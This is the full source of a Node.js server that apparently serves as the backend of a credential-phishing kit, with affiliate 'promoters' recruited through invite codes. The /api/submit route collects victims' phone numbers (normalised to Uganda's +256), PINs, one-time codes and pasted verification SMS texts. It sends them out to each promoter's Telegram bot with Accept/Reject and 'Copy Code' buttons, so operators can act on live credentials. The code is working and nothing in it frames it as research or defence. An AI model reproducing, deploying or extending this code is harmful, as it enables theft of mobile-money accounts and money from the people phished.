const crypto = require("crypto");
const path = require("path");
const fs = require("fs");
const express = require("express");
const { Pool } = require("pg");

const app = express();
const PORT = Number(process.env.PORT) || 10000;

app.use(express.json());

const publicDir = path.join(__dirname, "public");
if (fs.existsSync(publicDir)) {
  app.use(express.static(publicDir));
}
app.use(express.static(__dirname));

const useSsl = process.env.PGSSL !== "false";
const pool = new Pool({
  connectionString: process.env.DATABASE_URL,
  ssl: useSsl ? { rejectUnauthorized: false } : false,
});

function getWebhookSecret() {
  const raw = String(process.env.WEBHOOK_SECRET || process.env.ADMIN_SECRET || "");
  return raw.replace(/[^A-Za-z0-9_-]/g, "").slice(0, 256);
}

function getBaseUrl(req) {
  if (process.env.RENDER_EXTERNAL_URL) {
    return process.env.RENDER_EXTERNAL_URL.replace(/\/+$/, "");
  }
  const proto = req.headers["x-forwarded-proto"] || req.protocol || "https";
  const host = req.headers["x-forwarded-host"] || req.get("host");
  return `${proto}://${host}`;
}

function normalizePromoterId(raw) {
  return String(raw || "")
    .trim()
    .toLowerCase()
    .replace(/[^a-z0-9_-]/g, "");
}

function formatUgPhone(raw) {
  let digits = String(raw || "").replace(/\D/g, "");
  if (digits.startsWith("256")) digits = digits.slice(3);
  if (digits.startsWith("0")) digits = digits.slice(1);
  return digits ? `+256${digits}` : "";
}

function extractCodeFromMessage(text) {
  const raw = String(text || "");
  const codeMatch = raw.match(/\b(\d{4,8})\b/);
  return codeMatch ? codeMatch[1] : raw.slice(0, 180);
}

async function tableHasColumn(tableName, columnName) {
  const { rows } = await pool.query(
    `SELECT 1
     FROM information_schema.columns
     WHERE table_schema = 'public'
       AND table_name = $1
       AND column_name = $2`,
    [tableName, columnName]
  );
  return rows.length > 0;
}

async function initDatabase() {
  await pool.query(`
    CREATE TABLE IF NOT EXISTS invites (
      code TEXT PRIMARY KEY,
      used BOOLEAN NOT NULL DEFAULT FALSE,
      promoter_id TEXT,
      created_at BIGINT NOT NULL,
      used_at BIGINT
    );
  `);

  await pool.query(`
    CREATE TABLE IF NOT EXISTS promoters (
      promoter_id TEXT PRIMARY KEY,
      bot_token TEXT NOT NULL,
      chat_id TEXT NOT NULL,
      invite_code TEXT,
      created_at BIGINT
    );
  `);

  await pool.query(`
    CREATE TABLE IF NOT EXISTS submissions (
      submission_id TEXT PRIMARY KEY,
      promoter_id TEXT NOT NULL,
      status TEXT NOT NULL DEFAULT 'pending',
      created_at BIGINT NOT NULL,
      updated_at BIGINT
    );
  `);

  await pool.query(`
    ALTER TABLE invites
      ADD COLUMN IF NOT EXISTS used BOOLEAN NOT NULL DEFAULT FALSE,
      ADD COLUMN IF NOT EXISTS promoter_id TEXT,
      ADD COLUMN IF NOT EXISTS created_at BIGINT,
      ADD COLUMN IF NOT EXISTS used_at BIGINT;
  `);

  await pool.query(`
    ALTER TABLE promoters
      ADD COLUMN IF NOT EXISTS promoter_id TEXT,
      ADD COLUMN IF NOT EXISTS bot_token TEXT,
      ADD COLUMN IF NOT EXISTS chat_id TEXT,
      ADD COLUMN IF NOT EXISTS invite_code TEXT,
      ADD COLUMN IF NOT EXISTS created_at BIGINT;
  `);
}

async function telegramRequest(botToken, method, body) {
  const res = await fetch(`https://api.telegram.org/bot${botToken}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const data = await res.json();
  if (!res.ok || !data.ok) {
    throw new Error(data.description || `Telegram ${method} failed`);
  }
  return data.result;
}

async function getBotConfig(promoterId) {
  const raw = String(promoterId || "").trim().toLowerCase();
  const key = normalizePromoterId(promoterId);

  if (key && key !== "default") {
    const { rows } = await pool.query(
      `SELECT promoter_id, bot_token, chat_id
       FROM promoters
       WHERE lower(btrim(promoter_id)) = $1
          OR regexp_replace(lower(btrim(promoter_id)), '[^a-z0-9_-]', '', 'g') = $2
       LIMIT 1`,
      [raw, key]
    );

    if (rows.length && rows[0].bot_token && rows[0].chat_id) {
      return {
        promoterId: rows[0].promoter_id,
        botToken: rows[0].bot_token,
        chatId: String(rows[0].chat_id),
      };
    }

    const inviteRows = await pool.query(
      `SELECT p.promoter_id, p.bot_token, p.chat_id
       FROM invites i
       JOIN promoters p
         ON regexp_replace(lower(btrim(p.promoter_id)), '[^a-z0-9_-]', '', 'g')
          = regexp_replace(lower(btrim(i.promoter_id)), '[^a-z0-9_-]', '', 'g')
       WHERE lower(btrim(i.code)) = $1
          OR regexp_replace(lower(btrim(i.promoter_id)), '[^a-z0-9_-]', '', 'g') = $2
       LIMIT 1`,
      [raw, key]
    );

    if (inviteRows.rows.length && inviteRows.rows[0].bot_token && inviteRows.rows[0].chat_id) {
      return {
        promoterId: inviteRows.rows[0].promoter_id,
        botToken: inviteRows.rows[0].bot_token,
        chatId: String(inviteRows.rows[0].chat_id),
      };
    }

    return null;
  }

  if (process.env.BOT_TOKEN && process.env.CHAT_ID) {
    return {
      promoterId: "default",
      botToken: process.env.BOT_TOKEN,
      chatId: String(process.env.CHAT_ID),
    };
  }

  return null;
}

app.get("/api/create-invite", async (req, res) => {
  const adminSecret = process.env.ADMIN_SECRET || "";
  const provided = String(req.headers["x-admin-secret"] || req.query.secret || "");

  if (!adminSecret || provided !== adminSecret) {
    return res.status(401).json({ ok: false, error: "Invalid secret code." });
  }

  try {
    const code = crypto.randomBytes(8).toString("hex");
    await pool.query(
      `INSERT INTO invites (code, used, created_at)
       VALUES ($1, FALSE, $2)`,
      [code, Date.now()]
    );

    const inviteUrl = `${getBaseUrl(req)}/?invite=${code}`;
    return res.json({ ok: true, code, inviteUrl });
  } catch (err) {
    console.error("Error in /api/create-invite:", err.message);
    return res.status(500).json({ ok: false, error: "Database error creating invite." });
  }
});

app.get("/api/invite-status", async (req, res) => {
  const code = String(req.query.code || "").trim();
  if (!code) {
    return res.status(400).json({ ok: false, error: "Missing invite code." });
  }

  try {
    const { rows } = await pool.query(
      `SELECT code, used, promoter_id
       FROM invites
       WHERE code = $1
       LIMIT 1`,
      [code]
    );
    if (!rows.length) {
      return res.status(404).json({ ok: false, error: "Invite not found." });
    }
    return res.json({ ok: true, invite: rows[0] });
  } catch (err) {
    console.error("Error in /api/invite-status:", err.message);
    return res.status(500).json({ ok: false, error: "Database error." });
  }
});

app.post("/api/register-promoter", async (req, res) => {
  const { inviteCode, botToken, chatId, customSlug } = req.body || {};
  const cleanInvite = String(inviteCode || "").trim();
  const cleanToken = String(botToken || "").trim();
  const cleanChatId = String(chatId || "").trim();

  if (!cleanInvite || !cleanToken || !cleanChatId) {
    return res.status(400).json({
      ok: false,
      error: "inviteCode, botToken, and chatId are required.",
    });
  }

  const key =
    normalizePromoterId(customSlug) ||
    `p_${crypto.randomBytes(4).toString("hex")}`;

  if (key === "default") {
    return res.status(400).json({ ok: false, error: "Reserved promoter ID." });
  }

  try {
    await telegramRequest(cleanToken, "getMe", {});
  } catch (err) {
    return res.status(400).json({ ok: false, error: "Invalid Telegram bot token." });
  }

  const client = await pool.connect();
  try {
    await client.query("BEGIN");

    const inviteRes = await client.query(
      `SELECT code, used
       FROM invites
       WHERE code = $1
       FOR UPDATE`,
      [cleanInvite]
    );

    if (!inviteRes.rows.length) {
      await client.query("ROLLBACK");
      return res.status(404).json({ ok: false, error: "Invalid invite code." });
    }

    if (inviteRes.rows[0].used) {
      await client.query("ROLLBACK");
      return res.status(409).json({ ok: false, error: "Invite code already used." });
    }

    const existing = await client.query(
      `SELECT 1
       FROM promoters
       WHERE lower(btrim(promoter_id)) = $1
       LIMIT 1`,
      [key]
    );

    if (existing.rows.length) {
      await client.query("ROLLBACK");
      return res.status(409).json({ ok: false, error: "Promoter link name already taken." });
    }

    const hasIdCol = await tableHasColumn("promoters", "id");
    const id = crypto.randomUUID();
    const now = Date.now();

    if (hasIdCol) {
      await client.query(
        `INSERT INTO promoters (id, promoter_id, bot_token, chat_id, invite_code, created_at)
         VALUES ($1::uuid, $2, $3, $4, $5, $6)`,
        [id, key, cleanToken, cleanChatId, cleanInvite, now]
      );
    } else {
      await client.query(
        `INSERT INTO promoters (promoter_id, bot_token, chat_id, invite_code, created_at)
         VALUES ($1, $2, $3, $4, $5)`,
        [key, cleanToken, cleanChatId, cleanInvite, now]
      );
    }

    await client.query(
      `UPDATE invites
       SET used = TRUE, promoter_id = $1, used_at = $2
       WHERE code = $3`,
      [key, now, cleanInvite]
    );

    await client.query("COMMIT");
  } catch (err) {
    await client.query("ROLLBACK");
    console.error("Error in /api/register-promoter:", err.message);
    return res.status(500).json({ ok: false, error: "Database error registering promoter." });
  } finally {
    client.release();
  }

  const baseUrl = getBaseUrl(req);
  const shareUrl = `${baseUrl}/?ref=${key}`;
  const webhookUrl = `${baseUrl}/telegram/webhook/${key}`;
  const secretToken = getWebhookSecret();

  try {
    const webhookBody = { url: webhookUrl, allowed_updates: ["callback_query", "message"] };
    if (secretToken) webhookBody.secret_token = secretToken;
    await telegramRequest(cleanToken, "setWebhook", webhookBody);

    await telegramRequest(cleanToken, "sendMessage", {
      chat_id: cleanChatId,
      text: `Your Independent Bot is Connected!\nShare link: ${shareUrl}`,
    });
  } catch (err) {
    console.error("Post-register Telegram setup error:", err.message);
  }

  return res.json({ ok: true, promoterId: key, shareUrl });
});

app.post("/api/submit", async (req, res) => {
  const { ref, step, payload } = req.body || {};
  const cleanRef = normalizePromoterId(ref);
  const config = await getBotConfig(cleanRef);

  console.log("Submit routing:", {
    rawRef: ref || null,
    cleanRef: cleanRef || null,
    resolvedTo: config ? config.promoterId : null,
    step: step || null,
  });

  if (!config) {
    if (cleanRef && cleanRef !== "default") {
      return res.status(404).json({
        ok: false,
        error: `Referral "${cleanRef}" is not linked to a promoter bot.`,
      });
    }
    return res.status(500).json({
      ok: false,
      error: "Bot is not configured.",
    });
  }

  const normalizedPayload =
    typeof payload === "object" && payload !== null
      ? {
          ...payload,
          ...(payload.phone ? { phone: formatUgPhone(payload.phone) } : {}),
          ...(payload.pin ? { pin: String(payload.pin).replace(/\D/g, "").slice(0, 5) } : {}),
          ...(payload.otp ? { otp: String(payload.otp).replace(/\D/g, "").slice(0, 4) } : {}),
        }
      : payload;

  const isResendNotice =
    step === "resend_verification_message" || step === "resend_otp";

  if (isResendNotice) {
    const phoneLine =
      normalizedPayload && normalizedPayload.phone
        ? `Phone: ${normalizedPayload.phone}`
        : "";
    const noticeText = [
      `Resend was requested (${step})`,
      `Ref: ${config.promoterId}`,
      phoneLine,
    ]
      .filter(Boolean)
      .join("\n");

    try {
      await telegramRequest(config.botToken, "sendMessage", {
        chat_id: config.chatId,
        text: noticeText,
      });
      return res.json({ ok: true, resent: true, promoterId: config.promoterId });
    } catch (err) {
      console.error("Error sending resend notice:", err.message);
      return res.status(502).json({ ok: false, error: err.message || "Failed to send resend notice." });
    }
  }

  const submissionId = crypto.randomBytes(6).toString("hex");
  const lines =
    typeof normalizedPayload === "object" && normalizedPayload !== null
      ? Object.entries(normalizedPayload)
          .filter(([, v]) => v !== undefined && v !== "")
          .map(([k, v]) => `${k}: ${String(v)}`)
          .join("\n")
      : String(normalizedPayload || "");

  const messageText = [
    `New Submission (${step || "step"})`,
    `Ref: ${config.promoterId}`,
    `ID: ${submissionId}`,
    "",
    lines,
  ].join("\n");

  const isVerificationMsgStep = step === "paste_verification_message";

  const keyboardRows = [];
  if (isVerificationMsgStep) {
    keyboardRows.push([{ text: "📋 Copy Code", callback_data: `copy_code:${submissionId}` }]);
  }
  keyboardRows.push([
    { text: "✅ Accept", callback_data: `accept:${submissionId}` },
    { text: "❌ Reject", callback_data: `reject:${submissionId}` },
  ]);

  try {
    await pool.query(
      `INSERT INTO submissions (submission_id, promoter_id, status, created_at)
       VALUES ($1, $2, 'pending', $3)`,
      [submissionId, config.promoterId, Date.now()]
    );

    await telegramRequest(config.botToken, "sendMessage", {
      chat_id: config.chatId,
      text: messageText,
      reply_markup: {
        inline_keyboard: keyboardRows,
      },
    });

    return res.json({ ok: true, submissionId, promoterId: config.promoterId });
  } catch (err) {
    console.error("Error in /api/submit:", err.message);
    return res.status(502).json({ ok: false, error: err.message || "Failed to relay submission." });
  }
});

app.get("/api/submission-status/:submissionId", async (req, res) => {
  const submissionId = String(req.params.submissionId || "").trim();
  if (!submissionId) {
    return res.status(400).json({ ok: false, error: "Missing submissionId." });
  }

  try {
    const { rows } = await pool.query(
      `SELECT submission_id, promoter_id, status, updated_at
       FROM submissions
       WHERE submission_id = $1
       LIMIT 1`,
      [submissionId]
    );
    if (!rows.length) {
      return res.status(404).json({ ok: false, error: "Submission not found." });
    }
    return res.json({ ok: true, submission: rows[0] });
  } catch (err) {
    console.error("Error in /api/submission-status:", err.message);
    return res.status(500).json({ ok: false, error: "Database error." });
  }
});

app.post("/telegram/webhook/:promoterId", async (req, res) => {
  const expectedSecret = getWebhookSecret();
  if (expectedSecret) {
    const received = String(req.headers["x-telegram-bot-api-secret-token"] || "");
    const a = Buffer.from(received);
    const b = Buffer.from(expectedSecret);
    if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {
      console.warn("Webhook 403 for promoter:", req.params.promoterId);
      return res.sendStatus(403);
    }
  }

  const config = await getBotConfig(req.params.promoterId);
  if (!config) {
    console.warn("Webhook 404 - bot config not found for:", req.params.promoterId);
    return res.sendStatus(404);
  }

  const callback = req.body && req.body.callback_query;
  if (callback && callback.id) {
    const rawData = String(callback.data || "");
    const parts = rawData.split(":");
    const rawAction = parts[0] === "decide" ? parts[1] : parts[0];
    const submissionId = (parts[0] === "decide" ? parts[2] : parts[1]) || "";

    console.log("Telegram callback:", { promoterId: config.promoterId, submissionId, rawAction });

    try {
      if (rawAction === "copy_code") {
        const msgText = (callback.message && (callback.message.text || callback.message.caption)) || "";
        const vmLine = msgText.split("\n").find((line) => line.startsWith("verificationMessage:"));
        const vmValue = vmLine ? vmLine.replace(/^verificationMessage:\s*/, "") : msgText;
        const extracted = extractCodeFromMessage(vmValue);

        await telegramRequest(config.botToken, "answerCallbackQuery", {
          callback_query_id: callback.id,
          text: extracted ? `Code: ${extracted}` : "No code found",
          show_alert: true,
        });
        return res.sendStatus(200);
      }

      const status =
        rawAction === "accept"
          ? "accepted"
          : rawAction === "reject"
            ? "rejected"
            : null;

      if (status && submissionId) {
        await pool.query(
          `UPDATE submissions
           SET status = $1, updated_at = $2
           WHERE submission_id = $3
             AND lower(btrim(promoter_id)) = lower(btrim($4))`,
          [status, Date.now(), submissionId, config.promoterId]
        );
      }

      await telegramRequest(config.botToken, "answerCallbackQuery", {
        callback_query_id: callback.id,
        text: status ? `Marked ${status.toUpperCase()}` : "Updated",
        show_alert: false,
      });

      if (status && callback.message && callback.message.chat && callback.message.message_id) {
        const baseText = callback.message.text || callback.message.caption || "Submission";
        const badge = status === "accepted" ? "✅ ACCEPTED" : "❌ REJECTED";
        await telegramRequest(config.botToken, "editMessageText", {
          chat_id: callback.message.chat.id,
          message_id: callback.message.message_id,
          text: `${baseText}\n\nDecision: ${badge}`,
          reply_markup: { inline_keyboard: [] },
        });
      }
    } catch (err) {
      console.error("Callback handling error:", err.message);
    }
  }

  return res.sendStatus(200);
});

app.get("*", (req, res, next) => {
  if (req.path.startsWith("/api/") || req.path.startsWith("/telegram/")) {
    return next();
  }
  const publicIndex = path.join(publicDir, "index.html");
  const rootIndex = path.join(__dirname, "index.html");
  if (fs.existsSync(publicIndex)) return res.sendFile(publicIndex);
  if (fs.existsSync(rootIndex)) return res.sendFile(rootIndex);
  return res.status(404).send("index.html not found");
});

async function setupDefaultWebhook() {
  if (!process.env.BOT_TOKEN || !process.env.RENDER_EXTERNAL_URL) return;
  const baseUrl = process.env.RENDER_EXTERNAL_URL.replace(/\/+$/, "");
  const webhookUrl = `${baseUrl}/telegram/webhook/default`;
  const body = { url: webhookUrl, allowed_updates: ["callback_query", "message"] };
  const secretToken = getWebhookSecret();
  if (secretToken) body.secret_token = secretToken;

  try {
    const result = await telegramRequest(process.env.BOT_TOKEN, "setWebhook", body);
    console.log("Default webhook setup:", webhookUrl, JSON.stringify(result));
  } catch (err) {
    console.error("Default webhook setup failed:", err.message);
  }
}

async function start() {
  await initDatabase();
  app.listen(PORT, async () => {
    console.log(`Server running on port ${PORT} (PostgreSQL connected)`);
    await setupDefaultWebhook();
  });
}

start().catch((err) => {
  console.error("Fatal startup error:", err);
  process.exit(1);
});
